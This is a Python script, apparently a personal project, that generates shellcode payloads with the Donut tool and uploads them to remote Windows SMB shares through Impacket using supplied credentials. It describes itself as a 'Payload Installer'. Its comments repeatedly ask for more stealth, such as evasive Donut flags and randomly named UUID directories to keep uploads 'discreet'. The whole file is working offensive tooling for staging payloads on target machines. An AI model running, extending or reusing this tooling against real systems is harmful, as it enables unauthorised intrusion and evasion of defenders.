#!/usr/bin/env python3
#Instegrates Donut payloads with impacket SMB upload


import argparse
import hashlib
import json
import logging
import os
import subprocess
import sys
# this next import needed for UUID. Possibly name the share a UUID for stealth?
# import uuid

from datetime import datetime, timezone

from impacket.smbconnection import SMBConnection


# ============================================================
# CONFIGURATION
# ============================================================

ARTIFACT_DIR = "artifacts"
LOG_DIR = "logs"

os.makedirs(ARTIFACT_DIR, exist_ok=True)
os.makedirs(LOG_DIR, exist_ok=True)


# ============================================================
# LOGGING
# ============================================================

logging.basicConfig(
    filename=os.path.join(LOG_DIR, "donut_manager.log"),
    level=logging.INFO,
    format="%(asctime)s %(levelname)s %(message)s"
)

logger = logging.getLogger("DonutManager")


# ============================================================
# DONUT GENERATOR - Need to add more stealthy flags!
# ============================================================

class DonutGenerator:

    def __init__(self, executable="donut"):
        self.executable = executable

    def generate(self, input_file, output_file):

        if not os.path.isfile(input_file):
            raise FileNotFoundError(input_file)

        os.makedirs(
            os.path.dirname(os.path.abspath(output_file)),
            exist_ok=True
        )

        command = [
            self.executable,
            "-i", input_file,
            "-o", output_file
        ]

        subprocess.run(
            command,
            check=True,
            capture_output=True,
            text=True
        )

        logger.info("Artifact generated: %s", output_file)

        return output_file


# ============================================================
# ARTIFACT MANAGER
# ============================================================

class ArtifactManager:

    def __init__(self, directory=ARTIFACT_DIR):

        self.directory = directory

        os.makedirs(
            self.directory,
            exist_ok=True
        )

    def calculate_hash(self, filename):

        sha256 = hashlib.sha256()

        with open(filename, "rb") as file:

            for chunk in iter(
                lambda: file.read(65536),
                b""
            ):

                sha256.update(chunk)

        return sha256.hexdigest()

    def register(self, filename):

        metadata = {
            "filename": os.path.basename(filename),
            "sha256": self.calculate_hash(filename),
            "size": os.path.getsize(filename),
            "created": datetime.now(
                timezone.utc
            ).isoformat(),
            "generator": "Donut"
        }

        metadata_file = filename + ".json"

        with open(metadata_file, "w") as file:

            json.dump(
                metadata,
                file,
                indent=4
            )

        logger.info(
            "Artifact registered: %s",
            filename
        )

        return metadata

    def verify(self, filename, expected_hash):

        if not os.path.isfile(filename):
            raise FileNotFoundError(filename)

        actual_hash = self.calculate_hash(filename)

        return actual_hash.lower() == expected_hash.lower()

    def inventory(self):

        results = []

        for filename in os.listdir(self.directory):

            if not filename.endswith(".json"):
                continue

            path = os.path.join(
                self.directory,
                filename
            )

            with open(path) as file:
                results.append(json.load(file))

        return results


# ============================================================
# SMB ARTIFACT MANAGER
# ============================================================

class SMBArtifactManager:

    def __init__(self, remote_name, remote_host):

        self.connection = SMBConnection(
            remote_name,
            remote_host
        )

    def authenticate(
        self,
        username,
        password,
        domain=""
    ):

        self.connection.login(
            username,
            password,
            domain
        )

        logger.info(
            "SMB authentication successful: %s",
            self.connection.getRemoteHost()
        )

    def upload(
        self,
        share,
        local_file,
        remote_file
    ):
    # Generate a UUID directory name
    # uuid_dir = str(uuid.uuid4())

    # Build the remote path inside that UUID directory
    #remote_path = f"{uuid_dir}/{remote_file}"

        with open(local_file, "rb") as file:

            self.connection.putFile(
                share,
                remote_file,
                #will change remote_file to remote_path for next iteration
                file.read
            )

        logger.info(
            "SMB upload completed: %s",
            remote_file
        )
   # return uuid_dir
   # remove # and follow instructions to add UUID directory to be more discreet

    def download(
        self,
        share,
        remote_file,
        local_file
    ):

        with open(local_file, "wb") as file:

            self.connection.getFile(
                share,
                remote_file,
                file.write
            )

        logger.info(
            "SMB download completed: %s",
            remote_file
        )

    def disconnect(self):

        self.connection.logoff()


# ============================================================
# WINDOWS SERVICE MONITORING INTERFACE
# ============================================================

class ServiceMonitor:

    def __init__(self, dce):
        self.dce = dce

    def enumerate_services(self):
        """
        Read-only SCMR service enumeration.

        Connect this interface to the SCMR enumeration
        operations supported by your installed Impacket version.
        """

        raise NotImplementedError(
            "SCMR enumeration adapter requires implementation."
        )

    def get_status(self, service_name):
        """
        Read-only service status query.
        """

        raise NotImplementedError(
            "SCMR status adapter requires implementation."
        )


# ============================================================
# COMMAND HANDLERS
# ============================================================

def handle_generate(args):

    generator = DonutGenerator(args.donut)

    manager = ArtifactManager()

    output = generator.generate(
        args.input,
        args.output
    )

    metadata = manager.register(output)

    print("\n[+] Artifact generated")
    print("[+] File:", output)
    print("[+] SHA256:", metadata["sha256"])
    print("[+] Size:", metadata["size"])


def handle_verify(args):

    manager = ArtifactManager()

    result = manager.verify(
        args.file,
        args.hash
    )

    if result:
        print("[+] Integrity verified")
    else:
        print("[-] Integrity verification failed")


def handle_inventory(args):

    manager = ArtifactManager()

    inventory = manager.inventory()

    if not inventory:
        print("[-] No artifacts found")
        return

    for item in inventory:

        print("\n--------------------------")
        print("Filename:", item["filename"])
        print("SHA256:", item["sha256"])
        print("Size:", item["size"])
        print("Created:", item["created"])


def handle_smb_upload(args):

    smb = SMBArtifactManager(
        args.remote_name,
        args.remote_host
    )

    try:

        smb.authenticate(
            args.username,
            args.password,
            args.domain
        )

        smb.upload(
            args.share,
            args.file,
            args.remote_path
        )

        print("[+] SMB upload completed")

    finally:
        smb.disconnect()


def handle_smb_download(args):

    smb = SMBArtifactManager(
        args.remote_name,
        args.remote_host
    )

    try:

        smb.authenticate(
            args.username,
            args.password,
            args.domain
        )

        smb.download(
            args.share,
            args.remote_path,
            args.output
        )

        print("[+] SMB download completed")

    finally:
        smb.disconnect()


# ============================================================
# ARGUMENT PARSER
# ============================================================

def main():

    parser = argparse.ArgumentParser(
        description="Impacket Donut Payload Installer - A project by John Fawcett"
    )

    subparsers = parser.add_subparsers(
        dest="action",
        required=True
    )

    # GENERATE

    generate = subparsers.add_parser("generate")

    generate.add_argument("--input", required=True)
    generate.add_argument("--output", required=True)
    generate.add_argument("--donut", default="donut")

    generate.set_defaults(
        function=handle_generate
    )

    # VERIFY

    verify = subparsers.add_parser("verify")

    verify.add_argument("--file", required=True)
    verify.add_argument("--hash", required=True)

    verify.set_defaults(
        function=handle_verify
    )

    # INVENTORY

    inventory = subparsers.add_parser("inventory")

    inventory.set_defaults(
        function=handle_inventory
    )

    # SMB UPLOAD

    upload = subparsers.add_parser("smb-upload")

    upload.add_argument("--remote-name", required=True)
    upload.add_argument("--remote-host", required=True)
    upload.add_argument("--username", required=True)
    upload.add_argument("--password", required=True)
    upload.add_argument("--domain", default="")
    upload.add_argument("--share", required=True)
    upload.add_argument("--file", required=True)
    upload.add_argument("--remote-path", required=True)

    upload.set_defaults(
        function=handle_smb_upload
    )

    # SMB DOWNLOAD

    download = subparsers.add_parser("smb-download")

    download.add_argument("--remote-name", required=True)
    download.add_argument("--remote-host", required=True)
    download.add_argument("--username", required=True)
    download.add_argument("--password", required=True)
    download.add_argument("--domain", default="")
    download.add_argument("--share", required=True)
    download.add_argument("--remote-path", required=True)
    download.add_argument("--output", required=True)

    download.set_defaults(
        function=handle_smb_download
    )

    args = parser.parse_args()

    try:
        args.function(args)

    except Exception as error:

        logger.exception("Operation failed")

        print("[-] Error:", error)

        sys.exit(1)


# ============================================================
# ENTRY POINT
# ============================================================

if __name__ == "__main__":
    main()


##python donut_manager.py --help
## Install Donut separately and ensure its executable is available in your PATH.
## https://github.com/thewover/donut
